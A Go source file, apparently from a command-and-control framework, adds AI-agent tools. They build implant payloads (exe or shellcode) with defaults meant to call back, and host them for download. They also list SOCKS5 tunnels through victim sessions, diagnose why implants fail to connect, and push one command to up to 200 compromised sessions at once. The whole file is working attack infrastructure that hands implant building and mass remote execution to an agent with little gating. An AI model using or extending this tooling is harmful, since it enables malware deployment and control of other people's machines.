package api

// Agent 工具的新增实现（v1.5.2 / AGENT-PLAN L1 第一批）。
//
// 目标是把"服务端能做、但 AI 做不到"的能力补上，优先选三个投入产出最高的：
//   - payload_build：一句话出载荷（最大的能力缺口）
//   - tunnel_list：看清当前代理属于哪个会话、状态如何
//   - reachability_diag：“为什么不上线”的配置自检（只读）
//
// 等级：payload_build 为 danger（会编译/写磁盘）；两个 diag 类为 read。

import (
	"database/sql"
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"time"

	"toshell/internal/common/types"
	"toshell/internal/server/builder"
	"toshell/internal/server/database"
	"toshell/internal/server/logging"
)

// toolBuildPayload 把载荷构建包成一次工具调用：参数尽量少，默认值接近"能上线"。
func (s *Server) toolBuildPayload(params map[string]string) (interface{}, error) {
	osName := strings.ToLower(strings.TrimSpace(params["os"]))
	if osName == "" {
		osName = "windows"
	}
	arch := strings.ToLower(strings.TrimSpace(params["arch"]))
	if arch == "" {
		arch = "amd64"
	}
	format := strings.ToLower(strings.TrimSpace(params["format"]))
	if format == "" {
		format = "exe"
	}
	profile := strings.ToLower(strings.TrimSpace(params["profile"]))
	if profile == "" {
		profile = "light"
	}
	protocol := strings.ToLower(strings.TrimSpace(params["protocol"]))
	if protocol == "" && s.cfg != nil {
		protocol = strings.ToLower(s.cfg.Listener.Protocol)
	}
	name := strings.TrimSpace(params["name"])
	if name == "" {
		name = fmt.Sprintf("agent-%d", time.Now().Unix()%100000)
	}
	// 载荷名走与 HTTP 建网关相同的白名单，避免把路径带进磁盘路径
	if _, err := safePayloadName(name); err != nil {
		return nil, err
	}

	serverURL := strings.TrimSpace(params["server_url"])
	if serverURL == "" && s.cfg != nil {
		host := strings.TrimSpace(s.cfg.Listener.PublicHost)
		if host == "" {
			host = "127.0.0.1"
		}
		scheme := "http"
		if s.cfg.Listener.TLSEnabled {
			scheme = "https"
		}
		if protocol == "tcp" {
			serverURL = fmt.Sprintf("%s:%d", host, s.cfg.Listener.Port)
		} else {
			serverURL = fmt.Sprintf("%s://%s:%d", scheme, host, s.cfg.Listener.Port)
		}
	}

	opts := builder.BuildOptions{
		Name:      name,
		OS:        osName,
		Arch:      arch,
		Format:    format,
		Protocol:  protocol,
		ServerURL: serverURL,
		Profile:   profile,
		Language:  "go",
	}
	res, err := s.builder.Build(opts)
	if err != nil {
		return nil, err
	}
	saveData := res.Binary
	if format == "shellcode" {
		saveData = []byte(res.ShellcodeHex)
	}

	implantDir := "./implants"
	if s.cfg != nil && strings.TrimSpace(s.cfg.Implant.OutputDir) != "" {
		implantDir = s.cfg.Implant.OutputDir
	}
	if err := os.MkdirAll(implantDir, 0o755); err != nil {
		return nil, err
	}
	buildID := fmt.Sprintf("build-%d", time.Now().UnixNano())
	filename := buildID
	if ext := payloadExt(format, osName); ext != "" {
		filename = buildID + "." + ext
	}
	if err := os.WriteFile(filepath.Join(implantDir, filename), saveData, 0o755); err != nil {
		return nil, err
	}

	imp := &database.StoredImplant{
		ID: buildID, Name: name, Format: format, OS: osName, Arch: arch,
		Protocol: protocol, ServerURL: serverURL, Size: int64(len(saveData)),
		SHA256: res.SHA256, Filename: filename, CreatedAt: time.Now().Unix(),
	}
	if db := database.Get(); db != nil {
		if cerr := db.CreateImplant(imp); cerr != nil && cerr != sql.ErrNoRows {
			logging.Warn("builder", "工具建载荷落库失败（产物已在磁盘）：%v", cerr)
		}
	}

	out := map[string]interface{}{
		"id":         buildID,
		"name":       name,
		"format":     format,
		"os":         osName,
		"arch":       arch,
		"profile":    profile,
		"protocol":   protocol,
		"server_url": serverURL,
		"size":       len(saveData),
		"sha256":     res.SHA256,
		"download_url": payloadPanelURL(buildID),
	}
	if hosted := s.hostedPayloadURL(nil, imp); hosted != "" {
		out["hosted_url"] = hosted
	}
	return out, nil
}

// toolTunnelList 列出当前所有代理（含归属会话与运行态）。
func (s *Server) toolTunnelList(map[string]string) (interface{}, error) {
	runtime := map[string]interface{}{}
	s.socks5Mu.RLock()
	for id, srv := range s.socks5Servers {
		runtime[id] = srv
	}
	s.socks5Mu.RUnlock()

	type entry struct {
		SessionID string `json:"session_id"`
		Host      string `json:"session_host,omitempty"`
		User      string `json:"session_user,omitempty"`
		Alive     bool   `json:"session_alive"`
		Port      int    `json:"local_port"`
		Status    string `json:"status"`
		Remark    string `json:"remark,omitempty"`
	}
	out := make([]entry, 0, 8)
	if s.tunnelStore != nil {
		rows, err := s.tunnelStore.List()
		if err == nil {
			for _, r := range rows {
				e := entry{SessionID: r.ID, Port: r.LocalPort, Status: r.Status, Remark: r.Remark}
				if info, ierr := s.sessionMgr.GetSessionInfo(r.ID); ierr == nil && info != nil {
					e.Host, e.User = info.Hostname, info.Username
					e.Alive = true
				}
				out = append(out, e)
			}
		}
	}
	for id, srv := range runtime {
		dupe := false
		for _, e := range out {
			if e.SessionID == id {
				dupe = true
				break
			}
		}
		if dupe {
			continue
		}
		type portGetter interface{ GetPort() int }
		port := 0
		if pg, ok := srv.(portGetter); ok && pg != nil {
			port = pg.GetPort()
		}
		e := entry{SessionID: id, Port: port, Status: "running"}
		if info, ierr := s.sessionMgr.GetSessionInfo(id); ierr == nil && info != nil {
			e.Host, e.User, e.Alive = info.Hostname, info.Username, true
		}
		out = append(out, e)
	}
	return map[string]interface{}{"tunnels": out, "count": len(out)}, nil
}

// toolReachabilityDiag 只读自检：把"为什么不上线"的常见配置错位直接列出来。
func (s *Server) toolReachabilityDiag(map[string]string) (interface{}, error) {
	if s.cfg == nil {
		return nil, fmt.Errorf("服务端配置不可用")
	}
	l := s.cfg.Listener
	kind, tlsOn, certFP := s.ListenerRuntime()

	findings := make([]string, 0, 8)
	ok := true
	add := func(bad bool, msg string) {
		if bad {
			ok = false
			findings = append(findings, msg)
		}
	}

	add(l.Port == 0, "监听器端口为 0：载荷无法回连，先在设置/配置里填 `listener.port`")
	add(strings.TrimSpace(l.PublicHost) == "", "未配 `listener.public_host`：构建出的 server_url 会落到本机/回环，目标机回不来")
	add(strings.ToLower(l.Protocol) == "http" && l.TLSEnabled && strings.TrimSpace(l.CertFile) == "",
		"`listener.protocol=http` 且 `tls_enabled=true` 但未配 `cert_file`：TLS 不会生效")
	// v1.5.0：方案写了 https，就必须真在跑 TLS。旧实现会静默降级成明文，
	// 结果是"curl 能通、https 载荷永远不上线"——这里把它变成一条明确结论。
	if strings.EqualFold(strings.TrimSpace(l.Protocol), "https") || l.TLSEnabled {
		add(!tlsOn || certFP == "",
			fmt.Sprintf("协议要求 TLS（protocol=%s, tls_enabled=%v）但当前监听器 TLS 未生效（serving=%s, cert_fingerprint=%q）：按 https 构建的载荷会握手失败、永远不上线；确认 `cert_file`/`key_file` 或让监听器自动生成自签证书后重启",
				l.Protocol, l.TLSEnabled, kind, certFP))
	}
	add(kind == "tcp" && strings.HasPrefix(strings.ToLower(l.Protocol), "http"),
		fmt.Sprintf("配置协议是 %s，但实际跑的是 %s：请重启使配置生效", l.Protocol, kind))
	if tlsOn && certFP == "" {
		findings = append(findings, "已开 TLS 但未读到证书文件：检查 `cert_file` 路径与权限")
	}

	return map[string]interface{}{
		"ok":           ok,
		"findings":     findings,
		"listener":     map[string]interface{}{"serving": kind, "tls": tlsOn, "cert_fingerprint": certFP, "port": l.Port, "protocol": l.Protocol, "public_host": l.PublicHost},
		"payload_host": map[string]interface{}{"enabled": l.PayloadHostEnabled, "port": l.PayloadHostPort, "prefix": l.PayloadHostPrefix},
	}, nil
}

// toolSessionsBulkCommand 一条命令下发到多个会话（v1.5.0 Agent 工具）。
//
// 参数：command（必填）、session_ids（逗号分隔）或 all=true。
// 上限 200个会话；逐项返回结果，单个会话失败不中断其它会话。
func (s *Server) toolSessionsBulkCommand(params map[string]string) (interface{}, error) {
	cmd := strings.TrimSpace(params["command"])
	if cmd == "" {
		return nil, fmt.Errorf("command 必填")
	}
	var targets []string
	if strings.EqualFold(params["all"], "true") {
		for _, sess := range s.sessionMgr.List() {
			if sess != nil && sess.Info != nil && sess.Info.Status == "active" {
				targets = append(targets, sess.Info.ID)
			}
		}
	} else {
		for _, raw := range strings.Split(params["session_ids"], ",") {
			if id := strings.TrimSpace(raw); id != "" {
				targets = append(targets, id)
			}
		}
	}
	if len(targets) == 0 {
		return nil, fmt.Errorf("没有目标会话（传 session_ids 或 all=true）")
	}
	if len(targets) > 200 {
		targets = targets[:200]
	}

	type res struct {
		SessionID string `json:"session_id"`
		Host      string `json:"host,omitempty"`
		OK        bool   `json:"ok"`
		TaskID    uint64 `json:"task_id,omitempty"`
		Error     string `json:"error,omitempty"`
	}
	out := make([]res, 0, len(targets))
	succeeded := 0
	for _, sid := range targets {
		r := res{SessionID: sid}
		if info, err := s.sessionMgr.GetSessionInfo(sid); err == nil && info != nil {
			r.Host = info.Hostname
		}
		task, err := s.taskMgr.CreateCommand(sid, cmd, nil, 120)
		if err != nil {
			r.Error = err.Error()
			out = append(out, r)
			continue
		}
		r.OK, r.TaskID = true, task.ID
		succeeded++
		if s.listener != nil {
			if perr := s.listener.PushTask(sid, task); perr != nil {
				r.Error = "任务已建，推送失败：" + perr.Error()
			}
		}
		out = append(out, r)
	}
	return map[string]interface{}{
		"command": cmd, "total": len(out), "succeeded": succeeded, "results": out,
	}, nil
}

// toolTaskHistory 按会话/关键字回查历史任务（只读，证据链的基础）。
func (s *Server) toolTaskHistory(params map[string]string) (interface{}, error) {
	limit := 20
	if v := strings.TrimSpace(params["limit"]); v != "" {
		if n, err := strconv.Atoi(v); err == nil && n > 0 {
			limit = n
		}
	}
	if limit > 200 {
		limit = 200
	}
	keyword := strings.ToLower(strings.TrimSpace(params["keyword"]))
	sid := strings.TrimSpace(params["session_id"])

	var all []*types.TaskInfo
	if sid != "" {
		all = s.taskMgr.ListBySession(sid)
	} else {
		all = s.taskMgr.ListAll()
	}

	type row struct {
		ID        uint64 `json:"task_id"`
		SessionID string `json:"session_id"`
		Type      string `json:"task_type"`
		Command   string `json:"command,omitempty"`
		Status    string `json:"status"`
		ExitCode  int32  `json:"exit_code"`
		Output    string `json:"output,omitempty"`
		CreatedAt string `json:"created_at,omitempty"`
	}
	out := make([]row, 0, limit)
	for i := len(all) - 1; i >= 0 && len(out) < limit; i-- {
		t := all[i]
		if t == nil {
			continue
		}
		if keyword != "" {
			hay := strings.ToLower(t.Command + " " + t.Output + " " + t.TaskType)
			if !strings.Contains(hay, keyword) {
				continue
			}
		}
		created := ""
		if !t.CreatedAt.IsZero() {
			created = t.CreatedAt.Format(time.RFC3339)
		}
		out = append(out, row{
			ID: t.ID, SessionID: t.SessionID, Type: t.TaskType, Command: t.Command,
			Status: t.Status, ExitCode: t.ExitCode, Output: summarizeOutput(t.Output, 300), CreatedAt: created,
		})
	}
	return map[string]interface{}{
		"tasks": out, "count": len(out),
		"note": "output 是每条任务的前 300 字符摘要；完整内容用 task_result/task_wait 或 result_read 回读",
	}, nil
}
